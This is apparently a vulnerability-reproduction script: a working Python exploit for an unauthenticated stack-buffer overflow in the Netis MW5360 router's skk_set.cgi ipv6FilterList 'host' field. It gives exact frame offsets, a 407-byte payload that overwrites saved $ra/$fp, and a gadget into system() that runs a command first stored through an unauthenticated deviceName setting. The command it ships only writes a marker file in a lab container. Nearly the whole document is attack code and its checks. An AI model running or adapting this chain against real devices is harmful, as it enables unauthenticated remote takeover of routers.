"""VULN-mw5360-76-rce-ipv6filterlist-host -- Netis Systems MW5360 V1.0.1.7563
unauthenticated skk_set.cgi ipv6FilterList `host` stack-buffer overflow
(CWE-121, type-11 sscanf "%d,%s" into $fp+0x40) -> controlled $ra/$fp ->
system() command execution (CWE-94).

Strengthens VULN-mw5360-38 (the crash-only DoS entry of the same type-11
sscanf overflow, CVSS 7.5) to a working control-flow-hijack RCE.  The second
field of the `host` value ("<rule>,<rest>") is copied by `sscanf("%d,%s")`
with no width limit into loop_setTbl's 0x100-byte stack buffer at $fp+0x40;
a 407-byte string reaches saved $fp ($fp+0x1d0) and saved $ra ($fp+0x1d4)
and sscanf's trailing NUL completes the top byte of saved $ra.

  POST /cgi-bin/skk_set.cgi   (skk_set.cgi flags=1; default MIB -> login_flag=0,
                               no Cookie sent)
    -> skk_set 0x419790 -> loop_set 0x4193b4 -> setTblList 0x41653c
       -> loop_setTbl 0x41552c, type 11 branch 0x416118..0x4161e0
          frame 0x1d8: sw ra,0x1d4(sp); sw fp,0x1d0(sp); sw s0,0x1cc(sp)
          B = $fp+0x40 (0x100 buffer, memset at 0x415550)
          0x416134 jal sscanf(value, "%d,%s", $fp+0x174, $fp+0x40)  ; 0x427a90
          0x416148 jal strchr($fp+0x40, '/')  -> non-NULL required
          ... inet_pton(10, buf, $fp+0x174+2); memcpy(rec, $fp+0x174, 0x22)
        epilogue 0x416520: move sp,fp; lw ra,0x1d4(sp); lw fp,0x1d0(sp);
        lw s0,0x1cc(sp); addiu sp,sp,0x1d8; jr ra (0x416534)

Frame geometry relative to B = $fp+0x40:
  B+0x000..B+0x0ff  the 0x100-byte buffer
  B+0x18c           saved $s0 ($fp+0x1cc)
  B+0x190           saved $fp ($fp+0x1d0)
  B+0x194           saved $ra ($fp+0x1d4); 4th byte = sscanf's NUL
  B+0x198..B+0x1a4  caller arg slots ($fp+0x1d8..$fp+0x1e4: ctx/name/table/pMib)
A 407-byte %s string puts sscanf's NUL at B+0x197, so saved $ra becomes
0x0041xxxx without touching the arg slots above; we set the 3 low bytes to
0x38 0x02 0x41 -> 0x00410238.

Gadget 0x410238: addiu $t8,$fp,0xa0; move $a0,$t8; jal 0x429ca0 (system@plt).
saved $fp = DEST-0xa0 makes $a0 = DEST = pMib+0x1b = the deviceName MIB
string (oid 0x158), written beforehand by another unauthenticated
skk_set.cgi `time_set=1&deviceName=<cmd>`.  The command is kept in shared
MIB (not on the stack) because system()'s own frame reuses the stack below.

Checks (all must hold for PASS):
  1. baseline: GET /login.html -> 200;
  2. unauthenticated context: skk_get routerState login_flag=0;
  3. lab: container publishing the port is found; marker absent;
  4. control: host=1,::/128 -> 200 ["SUCCESS"], marker absent;
  5. setup: skk_set time_set=1&deviceName=<cmd> -> ["SUCCESS"];
  6. calibration: same-shape payload with saved $ra=0x416534 (self-loop) and
     saved $fp=0x11111111 spins the CGI; SIG found in its stack -> B; arg
     slot holds pMib; shared MIB holds <cmd> at pMib+0x1b;
  7. exploit: saved $fp=DEST-0xa0, saved $ra=0x410238 runs system(cmd);
     marker file content == REPRO_NONCE;
  8. exploited CGI gone; boa still serving /login.html 200.

Usage:
    python3 poc/vuln-mw5360-76-rce-ipv6filterlist-host.py --target http://127.0.0.1:PORT
    REPRO_NONCE=RV-... python3 ... --target 127.0.0.1 --port PORT
"""
import argparse
import http.client
import os
import re
import struct
import subprocess
import sys
import threading
import time
import traceback
import urllib.error
import urllib.parse
import urllib.request

SKKSET = "/cgi-bin/skk_set.cgi"
STATE_QUERY = "/cgi-bin/skk_get.cgi?mode_name=skk_get&wl_link=0&app=routerState"
PWN_FILE = "/tmp/v76_pwn"

PLEN = 0x197        # 407-byte %s string: sscanf NUL lands at B+0x197
FP_SLOT = 0x190     # B+0x190 = saved $fp ($fp+0x1d0)
RA_SLOT = 0x194     # B+0x194 = saved $ra ($fp+0x1d4); 4th byte = sscanf NUL
PMIB_SLOT = 0x1A4   # B+0x1a4 = arg slot a3 ($fp+0x1e4) = pMib shared segment
SLASH_OFF = 16      # a '/' right after MARK for strchr() at 0x416148
GADGET = 0x410238   # addiu $t8,$fp,0xa0 ; move $a0,$t8 ; jal system@plt
LOOP = 0x416534     # `jr $ra` at loop_setTbl epilogue: self-loop calibration
MARK = b"MARKERMARKERMARK"
SIG = b"\x11\x11\x11\x11" + b"\x34\x65\x41\x00"   # saved fp | saved ra (3 bytes + NUL)
STACK_SPAN = 0x800000
SHM_SPAN = 0xB000


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


def http_request(url, method="GET", headers=None, data=None, timeout=20):
    opener = urllib.request.build_opener(urllib.request.ProxyHandler({}))
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    n = nonce()
    if n and not any(k.lower() == "x-repro-nonce" for k in (headers or {})):
        req.add_header("X-Repro-Nonce", n)
    try:
        with opener.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:
        return 0, "<request failed: %s>" % e


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def parse_target(target, port_arg):
    t = target.strip()
    for p in ("http://", "https://"):
        if t.startswith(p):
            t = t[len(p):]
    t = t.rstrip("/")
    if "/" in t:
        t = t.split("/", 1)[0]
    host, port = t, port_arg
    if ":" in t and not t.startswith("["):
        h, p = t.rsplit(":", 1)
        if p.isdigit():
            host, port = h, int(p)
    if port is None:
        port = 80
    return host, int(port)


def find_container(port):
    try:
        r = subprocess.run(["docker", "ps", "--format", "{{.Names}} {{.Ports}}"],
                           capture_output=True, text=True, timeout=10)
    except Exception as e:
        return None, "docker ps failed: %s" % e
    for line in r.stdout.splitlines():
        if (":%d->" % port) in line:
            return line.split()[0], "ok"
    return None, "no container publishes that port"


def dexe(container, sh):
    try:
        r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "sh", "-c", sh],
                           capture_output=True, timeout=25)
        out = (r.stdout or b"") + (r.stderr or b"")
        return r.returncode, out.decode("utf-8", "replace")
    except Exception as e:
        return 1, "docker exec failed: %s" % e


def find_spinning_cgi(container):
    rc, out = dexe(container,
                   'for p in /proc/[0-9]*; do c=$(cat $p/cmdline 2>/dev/null | '
                   'tr "\\0" " "); case "$c" in *skk_set.cgi*) echo "$p $c";; esac; done')
    pids = []
    for line in out.splitlines():
        parts = line.split()
        if len(parts) > 1 and parts[1] == "/qemu-mipsel-static" and \
                parts[0].startswith("/proc/") and "skk_set.cgi" in line:
            pids.append(parts[0].split("/")[-1])
    return pids


def read_guest_stack(container, pid):
    rc, maps = dexe(container, "cat /proc/%s/maps" % pid)
    base = None
    for line in maps.splitlines():
        parts = line.split()
        if len(parts) == 5 and parts[1].startswith("rw") and "-" in parts[0]:
            a, b = parts[0].split("-")
            try:
                if int(b, 16) - int(a, 16) == STACK_SPAN:
                    base = int(a, 16)
                    break
            except ValueError:
                pass
    if base is None:
        return None, b""
    r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "dd",
                        "if=/proc/%s/mem" % pid, "bs=4096",
                        "skip=%d" % (base // 4096), "count=%d" % (STACK_SPAN // 4096)],
                       capture_output=True, timeout=40)
    return base, r.stdout or b""


def read_guest_mem(container, pid, addr, size):
    base = addr & ~0xFFF
    count = (addr - base + size + 0xFFF) // 0x1000 + 1
    r = subprocess.run(["docker", "exec", container, "/hostbin/busybox", "dd",
                        "if=/proc/%s/mem" % pid, "bs=4096",
                        "skip=%d" % (base // 4096), "count=%d" % count],
                       capture_output=True, timeout=40)
    out = r.stdout or b""
    return out[addr - base:addr - base + size]


def shm_mappings(container, pid):
    """[(start,end)] of the rw-s SYSV mappings of the guest process."""
    rc, out = dexe(container, "cat /proc/%s/maps" % pid)
    segs = []
    for ln in out.splitlines():
        mm = re.match(r"^([0-9a-f]+)-([0-9a-f]+)\s+(\S+).*SYSV", ln)
        if mm and "s" in mm.group(3):
            segs.append((int(mm.group(1), 16), int(mm.group(2), 16)))
    return segs


def build_payload(fp_val, ra_val):
    """407-byte sscanf %s string: MARK + '/' + saved $fp + saved $ra."""
    b = bytearray(b"A" * PLEN)
    b[0:len(MARK)] = MARK
    b[SLASH_OFF] = 0x2F
    b[FP_SLOT:FP_SLOT + 4] = fp_val.to_bytes(4, "little")
    b[RA_SLOT:RA_SLOT + 3] = ra_val.to_bytes(4, "little")[:3]
    return bytes(b)


def ipv6_body(payload):
    """POST body: host = "1," + payload (bytes encoded, '+' kept as %2B)."""
    val = b"1," + payload
    enc = urllib.parse.quote_from_bytes(val, safe="")
    rest = urllib.parse.urlencode([("ipv6FilterList", "add"), ("rule", "1"),
                                   ("proto", "3"), ("day", "127"),
                                   ("time", "0:00-23:59")])
    return ("ipv6FilterList=add&rule=1&host=" + enc + "&" + rest).encode()


def send_raw(host, port, body, nonce_val):
    def go():
        try:
            c = http.client.HTTPConnection(host, port, timeout=60)
            c.request("POST", SKKSET, body=body,
                      headers={"Content-Type": "application/x-www-form-urlencoded",
                               "X-Repro-Nonce": nonce_val})
            r = c.getresponse()
            print("[info] %s response: HTTP %s body=%r" % (
                SKKSET, r.status, r.read()[:120]))
        except Exception as e:
            print("[info] request ended: %s" % e)
    t = threading.Thread(target=go, daemon=True)
    t.start()
    return t


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True)
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = parse_target(args.target, args.port)
    base = "http://%s:%d" % (host, port)
    nonce_val = nonce()
    print("target=%s port=%d nonce=%s" % (host, port, nonce_val or "<none>"))

    checks = Checks()
    try:
        st, body = http_request(base + "/login.html")
        checks.add("baseline: GET /login.html -> 200", st == 200, "HTTP %s" % st)

        st, body = http_request(base + STATE_QUERY)
        m = re.search(r'"login_flag"\s*:\s*"([^"]+)"', body)
        lf = m.group(1) if m else "?"
        checks.add("unauthenticated context: skk_get routerState login_flag=0 "
                   "(no Cookie sent)", st == 200 and lf == "0",
                   "HTTP %s login_flag=%s" % (st, lf))

        cont, msg = find_container(port)
        checks.add("lab: container publishing the port is found", cont is not None,
                   "%s (%s)" % (cont, msg))
        if cont is None:
            finish("UNVERIFIED", "cannot find the lab container for port %d -- this PoC "
                   "needs the docker exec observation channel" % port)
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("baseline: marker file %s absent before the trigger" % PWN_FILE,
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # control: benign host value via standard urlencode
        ctl = urllib.parse.urlencode([("ipv6FilterList", "add"), ("rule", "1"),
                                      ("host", "1,::/128"), ("proto", "3"),
                                      ("day", "127"), ("time", "0:00-23:59")]).encode()
        st, body = http_request(base + SKKSET, method="POST", data=ctl,
                                headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add('control: POST skk_set.cgi ipv6FilterList=add host="1,::/128" '
                   '-> 200 ["SUCCESS"]', st == 200 and '"SUCCESS"' in body,
                   "HTTP %s body=%r" % (st, body[:80]))
        rc, out = dexe(cont, "test -e %s && echo EXIST || echo ABSENT" % PWN_FILE)
        checks.add("control: benign host leaves the marker file absent",
                   "EXIST" not in out, "probe=%r" % out[-80:])

        # command stored in shared MIB: deviceName (pMib+0x1b, oid 0x158)
        cmd = ":;echo %s>%s;kill -9 $PPID #" % (nonce_val, PWN_FILE)
        if len(cmd) > 64:
            finish("FAIL", "command length %d exceeds deviceName 64-char limit" % len(cmd))
        st, body = http_request(
            base + SKKSET, method="POST",
            data=urllib.parse.urlencode({"mode_name": "skk_set", "time_set": "1",
                                         "deviceName": cmd},
                                        quote_via=urllib.parse.quote).encode(),
            headers={"Content-Type": "application/x-www-form-urlencoded"})
        checks.add('setup: unauth skk_set.cgi time_set=1&deviceName=<cmd> -> ["SUCCESS"]',
                   st == 200 and '"SUCCESS"' in body, "HTTP %s body=%r" % (st, body[:80]))

        # calibration payload (same length as exploit)
        cal_payload = build_payload(0x11111111, LOOP)
        exp_probe = build_payload(0x2B48001B - 0xA0, GADGET)
        if len(ipv6_body(cal_payload)) != len(ipv6_body(exp_probe)):
            finish("FAIL", "calibration body length %d != exploit %d" %
                   (len(ipv6_body(cal_payload)), len(ipv6_body(exp_probe))))
        print("[info] body length=%d (calibration == exploit)" % len(ipv6_body(cal_payload)))
        dexe(cont, "rm -f /tmp/lock_all.lock; true")
        send_raw(host, port, ipv6_body(cal_payload), nonce_val)

        B = None
        hung_pid = None
        deadline = time.time() + 15.0
        while time.time() < deadline and B is None:
            for pid in find_spinning_cgi(cont):
                sbase, dump = read_guest_stack(cont, pid)
                if not dump:
                    continue
                idx = dump.find(SIG)
                if idx < 0:
                    continue
                cand = idx - FP_SLOT
                if cand < 0 or dump[cand:cand + len(MARK)] != MARK:
                    continue
                B = sbase + cand
                hung_pid = pid
                break
            if B is None:
                time.sleep(0.15)
        checks.add("calibration: spinning skk_set.cgi stack contains the signature; "
                   "B measured", B is not None,
                   ("B=0x%x pid=%s" % (B, hung_pid)) if B is not None else
                   "no signature in stack")

        dest = None
        if B is not None and hung_pid is not None:
            for a, b in shm_mappings(cont, hung_pid):
                shm = read_guest_mem(cont, hung_pid, a, b - a)
                off = shm.find(cmd.encode())
                if off == 0x1B:
                    dest = a + off
                    break
            checks.add("calibration: shared-MIB SysV mapping holds deviceName <cmd> at 0x1b",
                       dest is not None,
                       ("DEST=0x%x pMib=0x%x" % (dest, dest - 0x1B)) if dest is not None else
                       "cmd not found at offset 0x1b of any SysV mapping")
        if hung_pid is not None:
            dexe(cont, "kill -9 %s 2>/dev/null; true" % hung_pid)
        if B is None:
            finish("FAIL", "calibration failed: no spinning skk_set.cgi stack with the signature")
        if dest is None:
            finish("FAIL", "calibration failed: deviceName command not found in MIB")
        dexe(cont, "rm -f /tmp/lock_all.lock; true")

        # exploit
        exp_payload = build_payload(dest - 0xA0, GADGET)
        body_exp = ipv6_body(exp_payload)
        if len(body_exp) != len(ipv6_body(cal_payload)):
            finish("FAIL", "body length mismatch: exploit=%d calibration=%d" %
                   (len(body_exp), len(ipv6_body(cal_payload))))
        print("[info] exploit body length=%d dest=0x%x saved_fp=0x%x" % (
            len(body_exp), dest, dest - 0xA0))
        send_raw(host, port, body_exp, nonce_val)

        got = ""
        deadline = time.time() + 25.0
        while time.time() < deadline:
            rc, out = dexe(cont, "cat %s 2>/dev/null; echo RC=$?" % PWN_FILE)
            if "RC=0" in out:
                got = out.split("RC=")[0].strip()
                break
            time.sleep(0.15)
        checks.add("exploit: controlled $ra -> gadget jal system -> marker file written",
                   got == nonce_val, "marker=%r expected=%r" % (got[:80], nonce_val))

        left = find_spinning_cgi(cont)
        checks.add("exploit: exploited skk_set.cgi process is gone (killed via $PPID)",
                   len(left) == 0, "remaining=%r" % (left,))
        st, _ = http_request(base + "/login.html")
        checks.add("after exploit: boa still serving /login.html -> 200", st == 200,
                   "HTTP %s" % st)

        if not checks.all_ok:
            bad = [i["name"] for i in checks.items if not i["ok"]]
            finish("FAIL", "failed checks: %s" % "; ".join(bad)[:300])

        finish("PASS",
               "unauthenticated POST skk_set.cgi ipv6FilterList=add host=1,<407B> "
               "overflowed loop_setTbl() type-11 sscanf(\"%%d,%%s\") at $fp+0x40; saved "
               "$ra/$fp overwritten ($ra=0x410238 gadget: addiu t8,fp,0xa0; move a0,t8; "
               "jal system@0x429ca0), saved $fp=0x%x -> a0=0x%x = shared-MIB+0x1b holding "
               "deviceName <cmd> written by unauth skk_set; %s == REPRO_NONCE "
               "(B=0x%x, sscanf NUL at B+0x197 completes saved $ra)" % (
                   dest - 0xA0, dest, PWN_FILE, B))
    except SystemExit:
        raise
    except Exception:
        traceback.print_exc()
        finish("FAIL", "exception: %s" % traceback.format_exc(limit=1).replace("\n", " ")[:200])


if __name__ == "__main__":
    main()
